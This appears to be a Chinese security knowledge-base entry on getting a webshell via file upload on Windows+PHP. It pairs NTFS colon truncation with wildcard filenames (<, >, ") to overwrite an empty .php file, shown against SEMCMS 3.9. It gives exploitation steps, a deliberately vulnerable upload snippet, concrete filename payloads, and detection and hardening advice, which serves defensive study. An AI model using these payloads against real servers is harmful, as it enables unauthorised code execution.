---
id: web-generic-file-upload-windows-wildcard-filename-overwrite-php
title: Windows 文件名通配符覆盖 GetShell：冒号截断先建空 php 文件，再用 < > " 通配名覆盖写入（SEMCMS 3.9 上传）
type: scenario
domain: web
path: web/generic/file-upload
technique: windows-php-wildcard-filename-overwrite
aliases:
- Windows 文件名通配符上传
- PHP 通配符覆盖文件
- 冒号截断建空文件
- < > " 通配符匹配
- SEMCMS 上传 GetShell
- 伪白名单上传绕过
tags:
- file-upload
- windows
- php
- wildcard
- filename
- ads
- semcms
- webshell
- get-shell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V828
  verified_at: '2026-11-15T19:14:46+08:00'
  notes: 已对照原文全文与27张图逐张核对：Windows 通配符语义(< 0+、> 1、" 点号)、冒号截断生成 0 字节 7.php/ttt.jpg.php + :jpg:$DATA ADS(图08/16/23)、单 < 失败后用 << 覆盖(图17/24/25)、> 与 " 覆盖(图18/19/26/27)、SEMCMS 后缀 explode+strtolower+end、包含式 preg_match('/jpg|.../i')、$newname=test_input(wname).".".end($uptype)、$Imageurl 可控与 move_uploaded_file 拼接(图07/10/20/21)均一致；失败路径 111.jpg.php:.jpg<<< 只生成额外 ADS(图09/10/11)与原文辨析一致。已修正 PoC 中 7.p< 单 < 的表述为『实测单个未成功、两个以上成功』，staging/knowledge 同步。SEMCMS 3.9 仅为测试环境、利用依赖 Windows+PHP 特性，未设 versions；dedup 与 NTFS ADS/trailing dot 卡非同链。未在本机复现。
---

# 一句话结论

在 Windows + PHP 下，文件函数会把文件名中的 `<` 当作「匹配 0 个或多个字符」、`>` 当作「匹配 1 个字符」、`"` 当作「匹配点号」的通配符；先用冒号截断（如 `ttt.jpg.php:jpg`）写一个空的 `ttt.jpg.php`，再用含通配符的文件名（`ttt.jpg<<`、`ttt.p>>`、`ttt.jpg"php` 等）上传，实际覆盖的就是那个 `.php` 文件，从而把 PHP 内容写入可解析文件。SEMCMS 3.9 上传点「后缀部分可控 + 文件名可控 + 拼接后 move_uploaded_file」即用该思路在 Windows 上完成 GetShell。

# 原理

- **Windows/PHP 文件名通配符语义**：PHP 在 Windows 上的文件 API 使用 DOS 风格通配：`<` 匹配 0 个以上字符、`>` 匹配 1 个字符、`"` 匹配一个点号。例如 `7.p<` 可匹配 `7.php`，`7.p>>` 匹配 `7.php`，`7.p"` 也匹配 `7.php`；`ttt.jpg"php` 中 `"` 充当点号，整体匹配 `ttt.jpg.php`。
- **冒号截断先建空文件**：NTFS 的 `文件:流名` 语法会把冒号后的部分当备用数据流。上传/保存到 `ttt.jpg.php:jpg` 时，会生成一个 0 字节的 `ttt.jpg.php` 和一个存放实际内容的 ADS `ttt.jpg.php:jpg:$DATA`。直接访问 `ttt.jpg.php` 得到空文件，不会执行 ADS 中的 PHP——所以「冒号 + ADS 直接 getshell」在本场景不成立。
- **通配符覆盖写入**：在空 `ttt.jpg.php` 存在后，再以 `ttt.jpg<<` 之类的通配名写入，Windows 文件 API 会将通配符展开匹配到已存在的 `ttt.jpg.php`，覆盖其内容。覆盖后 `ttt.jpg.php` 即为可执行的 PHP 文件。
- **为什么 SEMCMS 能利用**：上传代码为 `$uptype = explode('.', $_FILES["file"]["name"]); $kuozm = strtolower(end($uptype)); if (preg_match('/jpg|jpeg|gif|png|doc|xls|pdf|rar|zip|bmp|ico/i', $kuozm))`，只判断后缀字符串是否「包含」图片/文档关键字，不是严格白名单；新文件名为 `test_input($_POST["wname"]) . "." . end($uptype)`，其中 `wname` 完全可控，后缀可构造成 `jpg<<`、`jpg"php` 等仍包含 `jpg` 的字符串；`$Imageurl = $_POST["imageurl"]` 还会拼在前面。最终 `move_uploaded_file($tmp, $Imageurl.$newname)`。
- **失败路径辨析**：若第二次直接用 `111.jpg.php:.jpg<<<`，通配符匹配的是带 ADS 后缀的名字（`111.jpg.php:.jpg...`），并不会匹配到目标空文件 `111.jpg.php`，因此无法覆盖；必须先让拼接结果的通配部分直接指向目标文件名（如 `ttt.jpg<<`）。
- **实测细节**：单个 `<` 在作者的测试中未匹配成功，使用两个及以上 `<` 才能匹配到目标；`>`（单个字符）与 `"`（点号）按语义分别匹配。

# 触发条件

- 目标为 Windows + PHP（依赖 PHP/Windows 文件名通配符与 NTFS 冒号语法）。
- 上传点的保存名由用户可控部分拼接而成（文件名可控，或后缀部分可控但只做包含式/黑名单校验）。
- 能先创建一个与目标同名的空 `.php` 文件（冒号截断或已有文件），并能再次写入同名文件。
- Web 容器会把上传目录中的 `.php` 当 PHP 解析，且上传目录可访问。
- 上传/保存函数（如 `move_uploaded_file`、`fopen`、`file_put_contents`）直接使用拼接后的路径，未对 `:`、`<`、`>`、`"` 做规范化。

# 利用步骤

1. 探测上传逻辑：确认文件名/后缀是否可控、校验是黑名单/包含式还是严格白名单、保存路径是否由输入拼接。
2. 用冒号截断创建空目标文件：让保存名成为 `ttt.jpg.php:jpg`（如 `wname=ttt.jpg.php:`、文件名为 `1.jpg`，拼接为 `ttt.jpg.php:` + `.` + `jpg`），目录中出现 0 字节 `ttt.jpg.php` 与 ADS。
3. 构造通配符覆盖名：上传内容为 `<?php phpinfo();?>` 的文件，文件名设为 `1.jpg<<`（后缀 `jpg<<` 通过包含式校验），使保存名为 `ttt.jpg<<`，匹配并覆盖 `ttt.jpg.php`。
4. 若 `<` 被过滤，改用 `>` 或 `"`：文件名 `1.p>>`（匹配 `1.php`）、`jpg"php`（`"` 匹配点号，拼成 `xxx.jpg.php`）。
5. 访问 `/上传目录/ttt.jpg.php` 验证 PHP 执行；随后替换为功能完整的 webshell。
6. SEMCMS 3.9 具体形态：`wname` 控制前缀、上传文件名的后缀控制尾部，`SEMCMS_Upload.php` 按上述拼接落盘，步骤 2-4 即可完成 GetShell。

# PoC

存在漏洞的上传逻辑最小形态（Windows + PHP）：

```php
<?php
$filename = $_FILES["file"]["name"];
$uptype = strtolower(end(explode(".", $filename)));
if (in_array($uptype, array('php', 'phtml'))) {
    die("不允许上传php文件!");
}
move_uploaded_file($_FILES["file"]["tmp_name"], $filename);
```

Windows 特性验证：

```text
# 1) 冒号截断：生成 0 字节 7.php + ADS 内容
filename="7.php:jpg"
# 2) 通配符覆盖 7.php（单个 < 未成功，两个以上 < 成功）
filename="7.p<<"     # 实测两个以上 < 匹配 7.php（单个 7.p< 未成功）
filename="7.p>>"     # > 匹配单个字符，>> 匹配 .php
filename="7.p\""     # \x22 匹配点号
```

SEMCMS 3.9 形态（`wname` 与上传文件名后缀拼接）：

```text
# 第一步：建空文件 ttt.jpg.php + ADS
wname=ttt.jpg.php:      file=1.jpg
# 第二步：用 << 覆盖 ttt.jpg.php
wname=ttt                file=1.jpg<<    # 保存名 ttt.jpg<<
# 或不用 <：用 " 匹配点号
wname=ttt                file=jpg"php    # 保存名 ttt.jpg"php -> ttt.jpg.php
```

未在本机复现；原文在 Windows/PHPStudy 环境完成覆盖并读回 PHP 内容。

# 变体与关联

- 同属 Windows 文件名特性上传绕过：[[web-generic-file-upload-windows-ntfs-data-stream-extension-bypass]]（`::$data` 默认流绕过后缀黑名单）、[[web-generic-file-upload-move-uploaded-file-trailing-dot]]（尾部 `/.` 归一化）、[[web-generic-file-upload-extension-blacklist-trailing-space]]（尾部空格）、[[web-generic-file-upload-yqexam-slicesave-trailing-dot-filemove-asp]]。
- 与 `::$data` 卡的区别：该卡绕过后缀校验直接落地 `shell.php`；本卡先建空 `.php` 再用通配符覆盖写入，解决「后缀无法构造成 php」的伪白名单场景。
- 变体：通配符可用 `<`（0+）、`>`（1 个）、`"`（点号）及其组合；先建空文件也可用已存在的合法上传文件；Windows 8.3 短文件名等其他特性可组合。
- 关联：SEMCMS 其他漏洞（前台注入、后台模板 getshell）为不同入口。

# 检测与防御

- **文件名规范化**：拒绝或剥离文件名中的 `:`、`<`、`>`、`"`、尾部点/空格与 ADS 标记；保存名使用服务端生成的随机名，不拼接用户输入。
- **严格扩展名白名单**：校验最终保存路径的后缀（而非上传 filename 的字符串是否包含关键字），并限制大小写与多重后缀。
- **目录与解析**：上传目录禁止 PHP 执行（`php_admin_flag engine off` 或独立存储域），禁止上传目录被直接访问；Windows 上监控 0 字节 `.php` 与 ADS 文件创建。
- **检测**：multipart filename 或保存参数中出现 `:`、`::$data`、`<`、`>`、`"`、尾部点/空格；上传目录出现新 `.php` 文件或 0 字节 `.php` 后紧跟写入行为。
- **加固**：升级/修复 CMS 上传逻辑，使用 `basename()`、白名单与随机文件名；对 `move_uploaded_file` 目标路径做 `realpath` 与规范字符检查；开启文件完整性监控。
